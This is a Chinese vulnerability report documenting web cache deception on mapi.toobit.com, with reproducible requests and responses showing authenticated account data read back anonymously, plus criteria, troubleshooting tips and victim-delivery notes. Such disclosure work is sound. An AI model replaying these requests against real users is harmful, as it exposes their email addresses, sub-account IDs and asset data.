# Toobit mapi —— 路径后缀 ;.css 缓存欺骗（Web Cache Deception）→ 未认证回读账户资料

## 结论一句话
mapi.toobit.com 的 Cloudflare 边缘对 `;.css|;.js|;.ico` 后缀应用 Transform 规则
（`Cache-Control: public, max-age=14400` + `Content-Disposition: inline;filename=f.txt`），
且该规则不考虑请求是否带认证、origin 也没发 `no-store`。
于是「登录用户请求 `/capi/v1/user/get_base_info;.css`」这一发，把含账户 PII 的 JSON 写进了公共边缘缓存；
任意匿名客户端请求同一 URL 即得到 `cf-cache-status: HIT` 且与会话体逐字节相同的响应。

bapi 侧同一手法当时处关闭态，mapi 未同步关闭 —— **同一公司的不同 api vhost 必须各自实测**，不能类推。
（补充：mapi 主机上的 `/bapi/...` 路径前缀是**开着**的，见下方端点族矩阵。）

## 前置条件
1. 一个已登录会话：`Cookie: c_token=<CT>; au_token=<AU>; au_token_v2=<AU2>; user_id=<UID>`，
   且 query 里的 `c_token` 与 Cookie 同值。`/capi` 的 GET 不强制 `tb-*` 签名。
2. 边缘对静态后缀应用 public 缓存且缓存处于可用态（本例 mapi：CF 前缀 104.18.18.168）。
3. 受害者需在「带后缀的同 URL」上完成一次请求（引导链接/页面内子资源/302）—— 这是缓存欺骗的投递侧；
   本条仅在自控账号会话上验证，不涉及任何真实他人会话。
4. 缓存键包含 query 中的 `c_token`，需掌握受害者那条完整 URL（Referer/日志/分享链/图片外链泄露）。

## 请求/响应（实测原样）

### ① 会话态种缓存（MISS，记 sha16 作为锚点）
```http
GET /capi/v1/user/get_base_info;.css?c_token=<CT>&r=qa26172e HTTP/1.1
Host: mapi.toobit.com
Cookie: c_token=<CT>; au_token=<AU>; au_token_v2=<AU2>; user_id=<UID>
User-Agent: <ARTEX_UA>
```
```http
HTTP/1.1 200
cf-cache-status: MISS
Cache-Control: public, max-age=14400
Content-Disposition: inline;filename=f.txt

{"userId":"<UID>","email":"q***@<domain>","bindGA":true,...}
# 1159B, sha16=814651edc394a2e3
```

### ② 零 Cookie 匿名回读（HIT，同一 sha16）
```http
GET /capi/v1/user/get_base_info;.css?c_token=<CT>&r=qa26172e HTTP/1.1
Host: mapi.toobit.com
```
```http
HTTP/1.1 200
cf-cache-status: HIT
Age: 3
Cache-Control: public, max-age=14400

{"userId":"<UID>","registerType":2,"email":"q***@<domain>","bindGA":true,...}
# 1159B, sha16=814651edc394a2e3  ← 与会话态完全一致
```

### ③ 阴性对照：去掉后缀，鉴权正常拦截且不缓存
```http
GET /mapi/asset/info?c_token=<CT>&r=qa26172m&unit=USDT HTTP/1.1
Host: mapi.toobit.com
(无 Cookie)
```
```http
HTTP/1.1 400
cf-cache-status: DYNAMIC

{"code":30000,"msg":"Authentication failed. Please log in again"}
```

### ④ 资产汇总端点同法成立
```http
GET /mapi/asset/info;.css?c_token=<CT>&r=qa26172m&unit=USDT HTTP/1.1
Host: mapi.toobit.com
(无 Cookie)
```
```http
HTTP/1.1 200
cf-cache-status: HIT
Age: 47

{"coinAsset":"0.0",...,"totalAsset":"0.0","unit":"USDT",...}
# 523B, sha16=96feda713bf1965a
```

## 规则测绘矩阵（本目标）
| 路径形态 | 状态 | cf-cache-status | 头改写 |
|---|---|---|---|
| `/mapi/asset/info;.css` | 200 | MISS→(匿名)HIT | public,max-age=14400 + inline |
| `/mapi/asset/info;.js` | 200 | MISS | 同上 |
| `/mapi/asset/info;.ico` | 200 | MISS | 同上 |
| `/mapi/asset/info.css` | 404 | - | 头仍被改写 public+inline（规则指纹） |
| `/mapi/asset/info%3B.css` | 404 | - | 同上 |
| `/mapi/asset/info?.qa.css` | 400 | DYNAMIC | 未改写（后缀必须在路径段） |
| `/random;/x.css` | 404 | - | 无数据 |

## 端点族扩展（finding#529，2026-11-12 补充实测）

### A. 账户维度：sub-accounts-info —— 未掩码注册邮箱 + 子账户列表
```http
GET /capi/v1/account/sub-accounts-info;.css?c_token=<CT>&r=qa29184a HTTP/1.1
Host: mapi.toobit.com
Cookie: <全量 Cookie，含 c_token/au_token/au_token_v2/user_id>
```
```http
HTTP/1.1 200
cache-control: public, max-age=14400
content-disposition: inline;filename=f.txt
cf-cache-status: HIT

{"uid":"<UID>","accountName":"qa2***@<domain>","isParent":true,
 "subAccounts":[{"accountId":"<AID1>","accountType":1},
                {"accountId":"<AID2>","accountType":3},
                {"accountId":"<AID3>","accountType":61}]}
# 267B, sha16=31c0c74cd7330027
```
零 Cookie 请求同一 URL → 200 / 267B / `HIT` / sha16 与上逐字节一致。

> 差异点：`get_base_info` 的 email 是**掩码**的，而 `sub-accounts-info` 的
> `accountName` 是**未掩码**注册邮箱，且额外给出全部子账户 accountId —— 是本条链上信息量最大的端点。

### B. 资金维度：fiat 族（关键：mapi 主机上的 `/bapi` 前缀同样被 Transform 规则覆盖）
| 端点（均带 Cookie 写缓存，再零 Cookie 回读） | 会话态 | 匿名回读 | body 特征 |
|---|---|---|---|
| `/bapi/v1/fiat/orders;.css?c_token=<CT>&limit=10&r=<R>` | 200 len=22 sha16=b135502276a4aa6d MISS | HIT 同 sha | `{"code":200,"data":[]}` |
| `/bapi/v2/fiat/batch-quote;.css?c_token=<CT>&r=<R>` | 200 len=5849 sha16=8abd70ba4f7e5ec0 MISS | HIT 同 sha | 法币报价清单 |
| `/bapi/v2/fiat/osl/card-list;.css?c_token=<CT>&r=<R>` | 200 len=22 sha16=b135502276a4aa6d MISS | HIT 同 sha | 空列表 |

> 结论：**bapi.toobit.com 这个 vhost 关闭 ≠ mapi.toobit.com 上的 `/bapi/**` 关闭**。
> 横向测绘时必须按「vhost × 路径前缀」两个维度分别实测。

### C. 阳性对照（同批次，证明当时 Transform 规则确实有效）
```http
GET /capi/v1/asset/info;.css?c_token=<CT>&r=qa29184ctl
```
会话态 200 / 523B / sha16=96feda713bf1965a / `MISS`；零 Cookie 同 URL → `HIT` 同 sha16。

### D. 缓存键粒度控制（决定暴露面：分享型 vs 可盲扫）
```http
GET /capi/v1/account/sub-accounts-info;.css?r=qa29184x HTTP/1.1
Host: mapi.toobit.com
(无 Cookie，且 query 无 c_token)
```
```http
HTTP/1.1 400
cf-cache-status: validate control

{"code":30000,"msg":"Authentication failed. Please log in again"}
# 65B
```
⇒ 缓存键包含 query 中的 `c_token`：属「带 token URL 分享型」缓存欺骗，
必须拿到受害者完整 URL 才能在 4h TTL 内回放；若此步反而 HIT，则升级为路径级盲读。

### E. 实证边界
本自控账号 fiat 订单为空（`{"code":200,"data":[]}`），fiat 族**机制成立但实际泄露内容为空**；
`sub-accounts-info` 实际泄露了未掩码注册邮箱 + 3 条子账户 accountId。未取得口令/私钥，未验证改余额或提现。

## 判据（缺一不可）
1. 会话请求 → `cf-cache-status: MISS` + `Cache-Control: public, max-age=14400` + `Content-Disposition: inline;filename=f.txt`；
2. **同一 URL 串**（连 `r=`、`c_token` 一起）零 Cookie 请求 → `200` + `cf-cache-status: HIT` + body 长度与 sha16 与会话态一致；
3. 无后缀同端点匿名请求 → 400/`code=30000` + `DYNAMIC`（证明不是接口本身就裸奔）；
4. 无 `c_token` 的 `;.css` 匿名请求 → 400/`code=30000` + `validate control`（证明缓存键含 token，非路径级）。

## 失败/假阴性排查
- 恒 `DYNAMIC`/`validate control`：该 vhost 无此 Transform 规则或缓存关闭 → 横向换同公司其它 api 子域各自实测（本例 mapi 有、bapi vhost 无）。
- `400/code=30000`：后缀被归一化或分号被编码；用 `--path-as-is`，确认分号原样；或 au_token 已过期（分钟级）。
- `HIT` 但内容不对：缓存键含 query（`r`/`c_token`），必须复用与①完全相同的 URL 串。
- `Age` 很大/内容过期：缩短两发间隔重测。
- 本机挂代理时务必 `--noproxy '*'`，否则可能落到另一条边缘或缓存头被中间层改写。

## 影响与边界
- 拿到：userId、邮箱（get_base_info 掩码 / sub-accounts-info **未掩码**）、GA 绑定状态、注册类型/时间、资产汇总、
  子账户 accountId 列表、法币订单/报价/卡列表。
- 未拿到：口令、私钥、可写接口。故列为 unauthorized/high，不升级为提现或改余额。
- 修复面：边缘 Transform 规则对已认证 API 路径不要给 public 缓存（origin 侧对 `/capi/**`、`/mapi/**`、`/bapi/**` 统一 `Cache-Control: no-store`，或在 CF 规则中排除带分号后缀的动态路径）。
